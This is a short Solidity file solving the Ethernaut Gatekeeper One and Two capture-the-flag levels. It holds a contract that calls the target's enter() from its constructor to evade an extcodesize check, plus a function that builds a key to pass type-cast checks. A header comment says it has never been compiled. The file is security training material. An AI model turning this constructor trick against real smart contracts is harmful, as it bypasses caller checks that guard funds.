// SPDX-License-Identifier: MIT
// Pass `extcodesize(msg.sender) == 0` together with `msg.sender != tx.origin` (Ethernaut Gatekeeper Two).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface IGate {
    function enter(bytes8 key) external returns (bool);
}

// Everything happens in the constructor: while it runs, address(this).code.length == 0.
contract FromConstructor {
    constructor(address t) {
        // Gatekeeper Two: uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ uint64(key) == type(uint64).max
        bytes8 key = bytes8(~uint64(bytes8(keccak256(abi.encodePacked(address(this))))));
        IGate(t).enter(key);
    }
}

// Gatekeeper One style: three casts on the key + gasleft() % 8191 == 0 (use GasBrute.sol for the gas part)
contract GateKeyOne {
    function key() external view returns (bytes8) {
        // uint32(k) == uint16(k)  and  uint32(k) != uint64(k)  and  uint32(k) == uint16(uint160(tx.origin))
        return bytes8(uint64(uint160(tx.origin))) & 0xFFFFFFFF0000FFFF;
    }
}
